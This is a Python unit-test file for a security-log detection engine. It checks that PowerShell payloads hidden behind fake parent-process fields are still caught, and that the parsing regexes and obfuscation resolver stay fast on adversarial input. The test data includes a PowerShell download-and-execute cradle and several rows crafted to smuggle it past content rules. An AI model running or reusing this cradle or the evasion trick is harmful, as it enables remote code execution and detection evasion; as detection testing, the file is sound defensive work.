r"""Round 11 (2026-12-16): the three items round 10 left open.

  1  A field-looking token inside a script block was parsed as a field of the row:
     `ScriptBlock: <benign> ¦ ParentImage: <payload>` hid the payload from every content rule
     (_texts leaves parent fields out). Only the source's own structure counts: a script field
     followed by a field its source never writes after it means the script held " ¦ ", so the
     row is cut and the whole Details is read.
  2  weighting._VARIABLE_PART and _PS_STRING were quadratic on one long field.
  3  The obfuscation resolver's literal reads were quadratic (iex + a run of quotes; a long
     ('a','a',...) list): past a work budget the row is read as code built at run time.

Synthetic values only.
"""
import os
import random
import re
import sys
import time
import unittest

_HERE = os.path.dirname(os.path.abspath(__file__))
for _p in (_HERE, os.path.join(os.path.dirname(_HERE), "modules/backend")):
    if _p not in sys.path:
        sys.path.insert(0, _p)

import _optional_deps  # noqa: F401,E402
from services.fusion import rules_detections as R, weighting as W  # noqa: E402
from services.fusion.mappers import details as DET  # noqa: E402
from services.fusion.schema import Entity  # noqa: E402

N = 32 * 1024
CRADLE = "iex (New-Object Net.WebClient).DownloadString('http://x/a')"


def ent(**attrs):
    return Entity(id="x", type="event", label="x", anomaly=0, severity="low", attrs=attrs)


def _clear():
    for f in ("_deobf_capped", "_expand_capped", "_literal_mask", "_closers", "_run_stems", "_last_hand_on"):
        getattr(R, f).cache_clear()


def _rep(s, n=N):
    return (s * (n // len(s) + 1))[:n]


class AFieldInsideAScriptIsNotAField(unittest.TestCase):
    HIDDEN = (
        f"ScriptBlock: Write-Host hi ¦ ParentImage: {CRADLE} ¦ Path: C:\\t\\x.ps1",
        f"ScriptBlock: Write-Host hi ¦ Path: C:\\t\\x.ps1 ¦ ParentProc: {CRADLE}",
        f"Payload: Write-Host hi ¦ ParentCmdline: {CRADLE}",
        f"Rule: r ¦ Cmdline: echo hi ¦ ParentImage: {CRADLE} ¦ Proc: C:\\w\\cmd.exe ¦ User: u",
    )

    def test_the_payload_is_read(self):
        for d in self.HIDDEN:
            _clear()
            self.assertTrue(DET.cut_by_delimiter(d), d)
            self.assertTrue(R.download_exec(ent(details=d)), d)

    def test_a_trusted_field_after_a_script_proves_nothing(self):
        d = "ScriptBlock: Invoke-Thing ¦ Proc: C:\\Windows\\explorer.exe"
        self.assertTrue(DET.cut_by_delimiter(d))
        self.assertFalse(W.own_text({"details": d})[1])

    def test_the_sources_own_shapes_are_not_cut(self):
        for d in ("ScriptBlock: Get-Date", "ScriptBlock: Get-Date ¦ Path: C:\\a.ps1",
                  "ContextInfo: Host Application = powershell ¦ Payload: x",
                  "Cmdline: a ¦ Proc: C:\\b.exe ¦ ParentProc: C:\\c.exe",
                  "Cmdline: a ¦ Proc: C:\\b.exe ¦ User: u ¦ ParentCmdline: p ¦ LID: 0x1 ¦ PID: 1",
                  "Rule: r ¦ Cmdline: a ¦ Proc: C:\\b.exe ¦ User: u",
                  "Svc: x ¦ Path: C:\\a.exe ¦ Acct: LocalSystem", "HostApplication: powershell.exe"):
            self.assertFalse(DET.cut_by_delimiter(d), d)
        self.assertTrue(W.own_text({"details": "ScriptBlock: Get-Date ¦ Path: C:\\a.ps1"})[1])

    def test_a_benign_parent_is_still_not_the_childs(self):
        d = f"Cmdline: notepad ¦ Proc: C:\\w\\notepad.exe ¦ User: u ¦ ParentCmdline: {CRADLE} ¦ LID: 0x1"
        self.assertFalse(R.download_exec(ent(details=d)))


# the acc69be4 patterns, for the differential
OLD_VARIABLE_PART = re.compile(r"\d{2,}|(?=[0-9a-f]*\d)[0-9a-f]{4,}|[_-][0-9a-f]{2,}$", re.I)
OLD_PS_STRING = re.compile(r"'(?:[^']|'')*'|\"(?:[^\"`]|`.)*\"", re.S)


class WeightingReadsAreLinear(unittest.TestCase):
    def test_same_matches_as_before(self):
        rnd = random.Random(11)
        for _ in range(20000):
            s = "".join(rnd.choice("ab0F9_-x z") for _ in range(rnd.randint(0, 16)))
            a, b = W._VARIABLE_PART.search(s), OLD_VARIABLE_PART.search(s)
            self.assertEqual(a and a.span(), b and b.span(), s)
            t = "".join(rnd.choice(["'", '"', "`", "''", '`"', "a", " ", "{", "}", "\n"])
                        for _ in range(rnd.randint(0, 16)))
            self.assertEqual(W._blank_ps_strings(t), OLD_PS_STRING.sub("''", t), t)

    def test_each_adversarial_input_under_a_second(self):
        for s in (_rep("a"), "a-f " + _rep("a"), _rep("ab_"), "_" + _rep("a"), _rep("a") + "1"):
            t0 = time.perf_counter()
            W.fixed_pipe_name(s)
            self.assertLess(time.perf_counter() - t0, 1.0, s[:20])
        for s in (_rep('`"'), '"' + _rep("`\"'"), _rep("'\"`")):
            t0 = time.perf_counter()
            W._blank_ps_strings(s)
            W.powershell_helper_definition("ScriptBlock: function Invoke-PSCopyFileToRemoteSession { " + s + " }")
            self.assertLess(time.perf_counter() - t0, 1.0, s[:20])


class LiteralReadsAreBounded(unittest.TestCase):
    ROWS = {
        "a run of quotes then +": "iex " + _rep("'") + "+",
        "quotes and plus": "iex " + _rep("''+"),
        "a long list": "iex ('" + _rep("a','") + "a')",
        "a long list, 8 KB": "iex ('" + _rep("a','", 8192) + "a')",
    }

    def test_each_reads_in_under_a_second_and_is_never_nothing(self):
        for name, cmd in self.ROWS.items():
            _clear()
            t0 = time.perf_counter()
            hit = R.runtime_exec(ent(ev_cmdline=cmd))
            dt = time.perf_counter() - t0
            self.assertLess(dt, 1.0, f"{name}: {dt:.2f} s")
            self.assertTrue(hit, name)

    def test_ordinary_scripts_still_resolve(self):
        _clear()
        self.assertIn("iex", R._deobf("# don't\n$c =  ('i','e','x') -join ''"))
        big = "; ".join(f"$v{i} = 'value {i}' + 'x'; Write-Host \"line {i}\"" for i in range(1500))
        self.assertFalse(R._deobf_capped(big)[1])
        self.assertFalse(R._deobf_capped("$a = @(" + ",".join(f"'item{i}'" for i in range(200)) + ")")[1])


if __name__ == "__main__":
    unittest.main()
